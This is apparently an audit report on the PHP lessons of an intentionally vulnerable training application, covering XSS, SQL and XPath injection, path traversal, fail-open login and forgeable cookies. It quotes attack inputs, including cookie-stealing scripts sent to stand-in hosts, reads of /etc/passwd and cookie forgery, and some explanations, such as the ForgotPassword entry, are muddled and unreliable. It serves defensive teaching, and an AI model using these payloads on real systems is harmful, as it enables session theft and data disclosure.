
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected Cross-Site Scripting via unsanitized POST parameters in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['user'])) {
            $userId = $this->getUserId($_POST['user']);
            $resource = $_POST['resource'];
            $userRole = \jf::$RBAC->Users->AllRoles($userId);
            $userRoleTitle = $userRole[0]['Title'];

            $string = "<h4>User $_POST[user] [".
                $userRoleTitle."] requested Resource $resource : ";

            if (\jf::Check($resource, $userId)) {

                $string .= "<span class='text-success'>Access Granted</span></h4>";
                if ($resource == "account_manager" && $userId != ($this->getUserId("Mark"))) {
                    $this->setCompleted(true);
                }

            } else {
                $string .= "<span class='text-danger'>Access Denied</span></h4>";
            }

            $this->htmlContent .= $string;
        }
```
- **Explanation**: The raw superglobals `$_POST['user']` and `$_POST['resource']` are concatenated directly into an HTML fragment (`$string`) which is appended to `$this->htmlContent` and later rendered by the lesson page. No `htmlspecialchars()`, encoding, or allow-list validation is applied. An attacker can craft a page that auto-submits a POST to this lesson endpoint (the parameters come from a plain form, so no CSRF token is checked either) with a payload such as `user=<img src=x onerror=/*...*/>` or `resource="><script>...</script>`. The payload is stored in the response body and executed in the victim's browser with the session cookie available, allowing session theft, state-changing actions against the application, or (as in this lesson) silent flipping of the `completed` flag via a forged request. The reflected value also enables HTML injection/phishing (e.g., injecting a fake login form). Note that `getUserId()` is safely parameterized (`SELECT ... where name = ?`), so the injection point is the unescaped output, not the query.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization check on the server-side "Delete" action (Broken Access Control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
            } elseif ($_POST['action'] == "Delete") {
                $loggedUser = $this->getSessionData(self::SESSION_NAME);

                if ($_POST['user'] == $loggedUser) {
                    //User trying to delete itself. Error!!
                    $this->addErrorMessage("Cannot delete itself");
                } else {

                    $loggedInUserRole = $this->getRole($loggedUser);
                    if ($loggedInUserRole == "employee") {
                        $this->setCompleted(true);
                    }

                    $this->deleteUser($_POST['user']);
                }
            }
```
- **Explanation**: The "Delete" button is only *rendered* for the `admin` role (`showScreen2()`, lines 191–197), but the handler never verifies the caller's role — the "administrative" check is purely presentational. The only server-side test is that the target is not the caller himself. Any authenticated user (e.g. the lowest-privileged `employee`, whose credentials are trivially known from the seed data) can bypass the UI restriction and issue `POST action=Delete&user=<id>` to permanently remove any account, including other managers and the admin. Repeating this against every row destroys the whole user table (unrecoverable data loss / denial of service). Note also that the retrieved `$loggedInUserRole` is only used to mark the lesson completed, which underlines that no enforcement is performed.

### [HIGH] Insecure Direct Object Reference: unauthorized "View" of any user's record (PII / credit card data)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:202`
- **CWE**: CWE-639
- **Evidence**:
```php
    private function showScreen3()
    {

        $userDetails = $this->getUsers($_POST['user']);
```
```php
            } elseif ($_POST['action'] == "View") {
                $this->showScreen3();
                return true;
```
- **Explanation**: The "View" handler takes the record identifier straight from the attacker-controlled `$_POST['user']` parameter and looks up whatever row matches, without checking that the requested id belongs to the authenticated session user (or that the caller's role is allowed to see it). An employee, who is only offered a dropdown containing his own id, can simply tamper with the POST body (`action=View&user=7`) or script enumeration over ids and read the full record of every account — name, home address, phone, salary and credit-card number / limit are rendered in the resulting table. This is a mass-disclosure of sensitive personal and payment data through a user-controlled key.

### [MEDIUM] Plaintext password storage and direct cleartext comparison; hard-coded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263`
- **CWE**: CWE-256
- **Evidence**:
```php
    private function validateLogin($user, $pass)
    {
        $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
        return (count($userResult) > 0 ? 1: 0);
    }
```
```php
            ('admin', 'John', 'Wayne', 'john', '129 Third St',
            'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Passwords are persisted in a `varchar(50)` column in cleartext (`reset()` seeds `larry`, `curly`, `john`, ...) and authenticated by a direct `password = ?` equality test, so no salted hash (bcrypt/argon2) or constant-time comparison is ever used. Anyone who obtains a database dump, a backup, or an injection/backup-file leak immediately gets usable credentials for every account — including the `admin` account whose username/password pair is hard-coded in this source file. Combined with the missing authorization checks above, the hard-coded/known credentials make full compromise of the "administrative" functionality reachable by anyone who can read the repository or guess the seeded passwords.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Fail-Open Authentication Bypass (Missing `password` Parameter)
- **File**: `challenges/single/FailOpenAuthentication/index.php:76`
- **CWE**: CWE-636 (Not Failing Closed) — see also CWE-287 (Improper Authentication)
- **Evidence**:
```php
                $this->saveSessionData(self::SESSION_NAME, $_POST['username']);

                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The session that represents an authenticated user (`login`) is created *before* the credentials are verified, and the "not authenticated" cleanup only happens in the non-exception branch. If the request omits the `password` parameter entirely (`POST username=webgoat&submit=...` with no `password`), the read of `$_POST['password']` emits an undefined-index error which, under a strict error/exception handler, is raised as an `ErrorException`. The `catch (\Exception $e)` block then leaves the session value in place and never calls `deleteSessionData()`, so the subsequent check `if ($user = $this->getSessionData(self::SESSION_NAME))` at line 99 treats the attacker as logged in. An attacker simply sends `username=webgoat` with the `password` field removed (or of an incompatible length/type forcing an error) and obtains a valid authenticated session without ever knowing the password — a complete authentication bypass. The correct pattern is to validate credentials first and only then create the session (fail closed), with the error path explicitly clearing the session.

### [HIGH] Reflected/Stored XSS via Unescaped `username` in Welcome Message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
    private function showWelcomeMessage($username)
    {
        $this->removeHTMLForm();
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
        <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
    }
```
- **Explanation**: `$_POST['username']` is stored verbatim into the session (line 76) and later concatenated directly into the HTML response with no output encoding (`htmlspecialchars` / `ENT_QUOTES`) and no context validation. An attacker can submit a username such as `<img src=x onerror=alert(document.cookie)>` (trivially, using the fail-open bypass above so the message is rendered). The payload is persisted in the session and executed in the victim's browser every time the page renders, enabling session/cookie theft, forged requests as the logged-in user, and page defacement — a self-XSS-to-stored-XSS escalation because the value survives across requests in the session.

### [MEDIUM] Hardcoded Authentication Credentials in Source
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: The valid login pair is embedded as constants in the application source. Anyone with read access to the repository, a deployed artifact, or a source-disclosure issue (backup files, `.git` exposure) obtains working credentials; combined with the fail-open logic above, the secret is effectively irrelevant since authentication can be bypassed without it. Credentials should be sourced from a secret store/configuration and verified with a salted hash (`password_verify`) rather than a plaintext constant.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Forced browsing / missing authorization – client‑controlled request parameter guards the privileged configuration page
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-862 (Missing Authorization) — see also CWE-425 (Direct Request) / CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
        if (preg_match("#/conf$#", $_REQUEST['__r'])) {
            $this->setCompleted(true);
            $this->showConfig();
        }
```
- **Explanation**: The only "gate" in front of the privileged page (`showConfig()`, described as *"Welcome to the configuration page. You can reset the admin password"*) is a pattern match on a request‑supplied parameter (`$_REQUEST['__r']`) that must end in `/conf`. There is no session/authentication check, no role check, and no server‑side verification that the current user is allowed to reach this functionality — the decision is taken entirely from data the attacker controls. An unauthenticated/low‑privileged attacker simply appends `__r=.../conf` to the lesson URL (e.g. `?lesson=ForcedBrowsing&__r=/some/path/conf`) and the server immediately renders the configuration/admin‑password‑reset functionality and marks the lesson completed. The same parameter is also used to flip persistent state (`setCompleted(true)`), so the "protection" and the completion bookkeeping can both be forced by any requester. In a real application this pattern is a textbook broken‑access‑control bug: sensitive administrative functionality is exposed by guessing a predictable URL instead of by enforcing authorization on the server side.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `$_POST['username']`
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
                //Show the password
                $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                $this->htmlContent .= $message;
```
- **Explanation**: The raw value of `$_POST['username']` is interpolated directly into the HTML response with no encoding (`htmlspecialchars`) or validation. Because the comparison on line 73 is a loose (`==`) string comparison against `"admin"`, an attacker can smuggle a payload while still satisfying the check — e.g. submitting `username=admin><img src=x onerror=alert(document.cookie)>` does not match, but the more reliable exploit path is a CSRF-driven form submission or simply any request where the reflected value reaches the page; more importantly the code shows the value is echoed verbatim, so any payload that passes the equality test (or when the guard is bypassed via the loose comparison / array-free variants) executes in the victim's browser. An attacker can craft a page that auto-submits this form (the endpoint accepts `submit`, `username`, `color`), causing arbitrary JavaScript to run in the victim's WebGoat session context. Impact: session cookie theft, session riding / actions performed as the logged-in user, defacement or phishing inside the trusted application origin, and disclosure of the rendered "password" string to a third party.

### [MEDIUM] Hardcoded credential (`admin` password) in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The privileged account name and its password (along with the secret "favorite color" used as a second authentication factor) are embedded as constants in the application source. Anyone who can read the repository, a decompiled/deployed source copy, or a leaked backup obtains fully valid credentials, and the page on line 81 additionally hands the password to any requester who guesses the two static factors. There is no lockout policy (line 62), so the static, guessable factors make credential compromise trivially reproducible. Fix: load secrets from a protected configuration/secret store outside the web root and never echo secrets to the client.

## challenges/single/HTTPOnly/index.php

### [HIGH] Session cookie issued without `HttpOnly` and `Secure` flags
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```php
        setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: `setcookie()` is called with the `$secure` parameter omitted and the `$httponly` parameter explicitly set to `false`. The resulting `Set-Cookie` header has no `HttpOnly`, no `Secure` and no `SameSite` attributes. Any XSS payload executed in the page can read the cookie via `document.cookie` and exfiltrate it to an attacker-controlled origin, and the cookie is also transmitted in clear text over plain HTTP, where a network attacker can sniff or hijack it (cookie tossing on the same host is also possible without `Secure`). Line 76 re-issues the same cookie and only toggles `HttpOnly`, but never adds `Secure`/`SameSite`, so the hardened path is still incomplete. The cookie should be created with `httponly = true`, `secure = true` and `samesite = 'Lax'/'Strict'` (or set via `session_set_cookie_params()`).

### [MEDIUM] Hard-coded, predictable session identifier
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```php
        setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);

        $this->htmlContent .= file_get_contents(__DIR__."/content.html");

        if (isset($_POST['httpOnly'])) {
...
                setcookie("unique2u", "SESSION-123456678", null, null, null, null, true);
```
- **Explanation**: The value of the authentication/session cookie is a constant literal string compiled into the source. Every deployment and every user receives exactly the same token, so an attacker who reads the value once (or obtains it from any other WebGoat instance, from source disclosure, or simply by guessing the literal) can replay it to impersonate any victim user — there is no per-session entropy, no server-side binding, and the value is never regenerated or invalidated. Session identifiers must be generated by a CSPRNG (`random_bytes()` / `session_start()`) and stored server-side.

### [LOW] Missing CSRF protection on state-changing request
- **File**: `challenges/single/HTTPOnly/index.php:81`
- **Evidence**:
```php
        // If the submission is correct
        if (isset($_POST['success'])) {
             $this->setCompleted(true);
        }
```
- **Explanation**: State is changed purely on the presence of a POST parameter, with no anti-CSRF token, no origin/referer check and no authentication of the request. An attacker page can auto-submit `POST {success=1}` (or `{httpOnly=true, success=1}`) to the victim's browser and silently mark the lesson complete / flip the cookie configuration, because the browser attaches the session cookie automatically. A synchronizer token pattern (plus `SameSite` on the session cookie) is required for these state-changing actions.

## challenges/single/HiddenFields/index.php

### [HIGH] Reliance on client-supplied price (hidden field) for the charged amount
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-807
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";
```
- **Explanation**: The price of the item is taken straight from the HTTP POST body (populated by an HTML hidden field) and is never validated against any server-side product/price table. An attacker using a proxy (Burp, curl, browser dev tools) simply modifies `price=...` (and/or `quantity=...`) before submitting, so the transaction is settled at an attacker-chosen amount — e.g. buying a $3000 item for $0.01. This is a classic parameter-tampering / business-logic flaw: the security- and money-relevant decision is made entirely on untrusted client input. The fix is to look up the price server-side from the product identifier and only accept a validated quantity (`is_numeric()` / integer cast plus range check).

### [HIGH] Lesson completion state decided from client-controlled input
- **File**: `challenges/single/HiddenFields/index.php:68`
- **CWE**: CWE-807
- **Evidence**:
```php
            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The "secure coding" success condition is evaluated from the same tamperable POST parameter. An attacker (or any user) can mark the check as completed simply by posting `price=1` (or by exploiting PHP's loose comparison with a crafted string/array-ish value), without ever demonstrating a correct client-side-control fix. Any authorization or business state that depends on a request parameter instead of server-side data can be trivially forged by the requester.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `username` parameter
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST value is only run through `urldecode()` (which is not an output encoder) and then concatenated directly into the HTML response body without any contextual escaping (`htmlspecialchars` / `filter_var`). An attacker submits a payload such as `<script>document.location='https://evil.tld/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) in the `username` field of the form; because the payload contains no `\n`, the `str_replace("\n", "<br>")` branch does not touch it and the raw markup is emitted straight into the page rendered inside the authenticated user's session. Since this lesson page lives inside the WebGoat application, the injected script runs with the victim's session cookie/access and can perform authenticated actions, steal session tokens, or deface/redirect the page. The same sink also allows log-spoofing style content injection (the intended lesson behaviour), but the unescaped HTML sink makes it a genuine reflected XSS. Fix: encode the value with `htmlspecialchars($userName, ENT_QUOTES, 'UTF-8')` before appending it to the output, and perform the CRLF handling on the encoded data.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via unsanitized POST parameter concatenated into query
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **Entry point**: `challenges/single/NumericSQLInjection/index.php:106`
- **CWE**: CWE-89
- **Evidence**:
```
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
```
            $queryResults = $this->getWeatherInfo($_POST['station']);
```
- **Explanation**: `$_POST['station']` is passed straight into `getWeatherInfo()` and concatenated into the SQL string with no quoting, escaping, validation, or bound parameter. Because the value lands in a *numeric* context (`WHERE station = <input>`), the attacker needs no quote characters at all. Posting `station=101 OR 1=1` dumps the whole table; `station=1 UNION SELECT ...` allows arbitrary column extraction from any table the DB user can read (credentials, other users' data), and depending on the driver/config stacked statements can be used for destructive DDL/DML. The code also echoes the constructed query back to the user (line 88-89), which further aids exploitation. Impact: full read (and potentially write/destroy) of the application database.

### [HIGH] Reflected Cross-Site Scripting via unescaped POST parameter in response
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated directly into the HTML response with no `htmlspecialchars()`/output encoding. An attacker crafts a page that auto-submits this form (or simply lures a user with a crafted POST/intercepted request) containing a payload such as `1</div><script>/*...*/</script>` or an event-handler-based payload in the reflected alert box. The script executes in the victim's origin, enabling session/cookie theft, CSRF-style state changes on the app, and defacement. The same unescaped-output pattern is repeated for database values at lines 109-116 and 69, which becomes a second-order XSS vector once data is written through the SQL injection above.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal / Arbitrary File Read via unsanitized `file` POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:87`
- **CWE**: CWE-22
- **Evidence**:
```php
        if (isset($_POST['file'])) {

            $fileName = $_POST['file'];
            $filePath = $allowedDir.$fileName;

            if (file_exists($filePath)) {
                // Add pre tags so that file is displayed in actual format
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: `$_POST['file']` is concatenated directly onto the "allowed" directory with no normalization or containment check. There is no validation that the resolved path stays inside `$allowedDir`, so an attacker can simply submit `file=../../../../etc/passwd` (or any relative traversal such as `....//....//etc/passwd`) and the resulting `$filePath` escapes the intended directory. `file_get_contents()` then returns the contents of any file the web-server user can read, and the content is rendered straight back into the response. This allows unauthenticated disclosure of application source code (`index.php`, other lessons, configuration), secrets/credentials in config files, and OS files such as `/etc/passwd`. Because `file_get_contents()` honors PHP stream wrappers, `file=php://filter/convert.base64-encoderesource=...` can also be used to exfiltrate raw source, and wrappers like `phar://`/`data://` may enable further abuse depending on the PHP configuration — a common escalation path toward code execution.

### [HIGH] Reflected Cross-Site Scripting via unsanitized `file` parameter echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
                // Add pre tags so that file is displayed in actual format
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
                $this->htmlContent .= "</pre>";
```
- **Explanation**: `$fileName` is taken verbatim from `$_POST['file']` and interpolated into the HTML output with no HTML-encoding (`htmlspecialchars`) and no validation. Although `file_exists()` must pass, the attacker controls the traversal string, so a payload that also names an existing file works, e.g. `file=../../../../../etc/passwd?%20onmouseover=alert(document.cookie)x` will fail, but payloads such as `file=../../../../tmp/x<svg onload=alert(1)>.html` — or any path whose trailing component forms valid markup while the file exists — get emitted into the page. Additionally, the contents of the traversed file are inserted without escaping (line 92), so any attacker-influenced file content (uploaded files, log files containing user input) is rendered as live HTML/SVG/script, giving stored/reflected script execution in the victim's session. This enables session/cookie theft, CSRF-token harvesting, and actions performed as the logged-in user.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected Cross-Site Scripting via user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
        $this->htmlContent .= $emailContent;
```
  fed by:
```
        if (isset($_POST['stage1'])) {  // Stage 1 submission
            $validLink = "?SID=";
            if (strpos($_POST['content'], $validLink)) {
                // If SID is present in the URL
                $this->saveSessionData(self::SESSION_LEVEL, 2);  // Stage 2
                $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: The raw `$_POST['content']` value is stored in the session and later appended verbatim to `$this->htmlContent`, which is rendered into the response by the base lesson without any HTML/JS escaping. An attacker can submit a crafted "email" containing `?SID=` (to pass the `strpos` check) plus a payload such as `?SID=<img src=x onerror=fetch('//evil/'+document.cookie)>` (or `<script>` for a victim who submits the form). Because the payload is persisted in the session it can be delivered on every subsequent page load, allowing full session/cookie theft, forced actions as the victim, or defacement of the lesson page.

### [HIGH] Host header / request URI injection into HTML attribute (reflected XSS)
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
        $anchor = "<a href='?'";
        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

        $this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: Both `HTTP_HOST` and `REQUEST_URI` are fully attacker-controlled and are interpolated into an HTML attribute with no quoting/encoding and no validation. A request such as `POST /SessionFixation?x=' onfocus=alert(1) autofocus x='` breaks out of the `href='...'` attribute and injects arbitrary HTML/JavaScript (CWE-79). Additionally, a spoofed/absolute `Host:` header (e.g. when a proxy forwards it) injects an attacker-controlled host into the anchor, producing an open redirect / credential-phishing link rendered by the server. This is triggered automatically on the initial stage-1 page load.

### [HIGH] Authentication bypass through loose (`==`) comparison (type juggling)
- **File**: `challenges/single/SessionFixation/index.php:89`
- **CWE**: CWE-697
- **Evidence**:
```
            if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                // Valid Login
                $this->saveSessionData(self::SESSION_LEVEL, 4);
```
- **Explanation**: The credential check uses PHP's non-strict `==` operator on raw request data. When `username` and `password` are submitted as arrays (e.g. `username[]=x&password[]=y`), PHP compares an array with a string and always evaluates the array as "greater", so both comparisons return `true`. Any unauthenticated attacker can therefore reach level 4 without knowing the credentials. The same non-strict comparison also makes the check vulnerable to magic-hash/`0e` style juggling for string inputs. `hash_equals()` with `===` should be used instead.

### [MEDIUM] Hardcoded credentials for the login stage
- **File**: `challenges/single/SessionFixation/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
  with the same secret disclosed in the lesson hints and source:
```
            'Stage 3: Log in as Jane with user name jane and password tarzan',
```
- **Explanation**: The authentication secret is embedded in the source code rather than in a credential store, and it is additionally printed in the application's own hint output. Anyone with read access to the repository (or to the rendered stage-3 page) obtains valid login material, and the same constant is reused for every deployment since there is no per-user/per-install secret. This also removes any possibility of rotating the credential without a code change.

## challenges/single/WeakAuthenticationCookie/index.php

### [CRITICAL] Forgeable Authentication Cookie – Identity Taken From a Client-Supplied Token Built With a Hardcoded Salt and Reversible "Encryption"

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-287 (also CWE-330 / CWE-327)
- **Evidence**:
```
    // If cookie already exists, verify it
    if (isset($_COOKIE[self::AUTH_COOKIE])) {

        if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
            $this->showWelcomeMessage(self::USERNAME1);
        } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
            $this->showWelcomeMessage(self::USERNAME2);
        } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
            // If the cookie is correctly guessed
            $this->showWelcomeMessage(self::USERNAME3);
            $this->setCompleted(true);
        }
    }
```
- **Explanation**: Server-side identity is derived **entirely** from a client-controlled cookie, and that cookie is nothing more than `username + "12345"` run through `encode()` (see below), which increments every byte by one and reverses the string — a trivially reversible, key-less transform. Because the algorithm and the salt (`12345`) are in the source, an attacker can mint a valid session token for *any* user without ever authenticating: `encode("alice12345")` = `bmjdf23456` reversed = `65432fdjmb`, so `Cookie: AuthCookie=65432fdjmb` makes the application render the welcome page for `alice` and grant that user's privileges/lesson state. There is no server-side session store, signature, MAC or entropy, so the cookie cannot be revoked, bound to a browser, or detected as forged.

### [HIGH] "Encryption" Routine Is a Reversible Caesar Cipher (No Cryptographic Protection of the Token)

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: `encode()` performs `chr(ord(c)+1)` plus `strrev()`, which is a deterministic, key-free bijection: `decode()` is a one-line inverse. Any observer or attacker who sees a legitimate cookie (network sniffing, XSS, browser history, shared machine) instantly recovers `username || SALT` and can then enumerate the entire user space (`webgoat`, `owasp`, `alice`, …) to produce valid tokens. This is what turns the cookie into a pure authentication bypass rather than merely a confidentiality issue.

### [MEDIUM] Hardcoded Credentials and Hardcoded Authentication Salt in Source

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
    const AUTH_COOKIE = "AuthCookie";
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: Valid account names *and passwords* (`webgoat`/`webgoat`, `owasp`/`owasp`) plus the token salt are embedded in the source, so anyone with repository/source access (or any information leak, backup file exposure, or stack-trace disclosure) can log in directly and can also forge cookies for arbitrary users. A salt must be per-deployment secret and per-user unique; a 5-character constant salt in source gives zero protection even if the transform were stronger.

### [MEDIUM] Authentication Cookie Set Without Secure, HttpOnly or SameSite Attributes

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-614 (Sensitive Information in Cookie Without Secure Attribute; see also CWE-1004 / CWE-1275)
- **Evidence**:
```
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
                $this->showWelcomeMessage($_POST['username']);
            } elseif ($_POST['username'] == self::USERNAME2 && $_POST['password'] == self::USERNAME2) {
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME2.self::SALT));
```
- **Explanation**: `setcookie()` is called with only name/value, so the session token is issued without `Secure`, `HttpOnly` or `SameSite`. Consequences: the cookie is transmitted over plain HTTP and can be captured via network MITM or on-the-wire sniffing; it is readable by any JavaScript running on the page (any reflected/stored XSS, or a third-party script/CSS injection) and therefore trivially exfiltrated; and it is sent on cross-site requests, enabling CSRF-style use of the authenticated session. Same flaw exists on the logout `setcookie()` at line 84.

### [MEDIUM] Logout Does Not Invalidate the Session Token; Token Never Expires

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:83`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
        // If logout is clicked
        if (isset($_POST['logout'])) {
            setcookie(self::AUTH_COOKIE, "", time() - 3600);
            unset($_COOKIE[self::AUTH_COOKIE]);
        }
```
- **Explanation**: "Logging out" only tells the browser to drop the cookie; nothing server-side is destroyed (there is no server-side state to destroy) and the login `setcookie()` at lines 72/75 is issued with **no expiry at all**. A token that was copied before logout stays permanently valid and can be replayed forever, including by anyone who obtains it from a shared computer, proxy log, or referrer/`document.cookie` leak. Because the token is a static function of the username, it can never be rotated or revoked.

## challenges/single/XPATHInjection/index.php

### [CRITICAL] XPath Injection in Login Query (Authentication Bypass)
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-943 (Improper Neutralization of Special Elements in Data Query Logic) / CWE-89 equivalent for XPath
- **Evidence**:
```
            try {
                $employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");

                if (count($employees) == 0) {
                    $this->addErrorMessage("Login Failed.");
                }
```
- **Explanation**: The raw `$_POST['username']` and `$_POST['pass']` values are interpolated directly into the XPath expression string with no escaping, quoting of single quotes, validation, or use of parameterized/variable bindings (`XPath::registerXPathNamespace` + bound variables do not exist for XPath in PHP, so manual neutralization is required). An attacker breaks out of the literal `'...'` and injects arbitrary XPath logic. For example, submitting `username = ' or '1'='1' or '1'='1` and any password yields the expression `/employees/employee[loginID='' or '1'='1' or '1'='1' and passwd='' or '1'='1']`, which matches every `<employee>` node — bypassing authentication entirely and dumping all `loginID`, `accountno` and `salary` values into the response (lines 81–88). Because XPath functions are available, the attacker can also enumerate the document node-by-node with substring/comparison oracles (`substring(loginID,1,1)='a'`) to brute-force credentials one character at a time, and use union-like alternatives (`' or ''='` , `'] | //employee[x='`) to read any other element in the XML. This gives full authentication bypass and mass disclosure of the protected employee/credential data; the only mitigating factor is that malformed expressions are swallowed by the generic `catch`, which does not prevent blind extraction.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting via unescaped `pin` POST parameter
- **File**: `challenges/single/XSS1/index.php:72`
- **CWE**: CWE-79
- **Evidence**:
```php
            $pin = $_POST['pin'];

            if (!is_numeric($pin) || (strlen($pin) != 3)) {
                $message = "Sorry, the pin '$pin' is Invalid";
                $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
            } else {
```
- **Explanation**: The raw `$_POST['pin']` value is interpolated into `$message` and concatenated directly into `$this->htmlContent`, which is later emitted as HTML with no output encoding (no `htmlspecialchars()`/`htmlentities()`, no context-aware escaping). The guard `!is_numeric($pin)` does *not* sanitize anything — it actually routes any non-numeric input (i.e. all HTML/JS payloads) into the reflected branch. An attacker crafts a page containing an auto-submitting form (or uses CSRF/social engineering, since the payload travels in POST) targeting this endpoint with `pin=<script>document.location='http://evil.tld/?c='+document.cookie</script>`. When a logged-in victim submits it, the script executes in the application origin, allowing theft of the `JSESSIONID` session cookie (session hijacking), reading/modifying the credit-card form fields present on the same page, and performing authenticated actions as the victim. Fix: HTML-encode the value (e.g. `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')`) before embedding it in the response, and validate the PIN against a strict `^\d{3}$` pattern rather than `is_numeric()`.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unsanitized message rendered into HTML
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
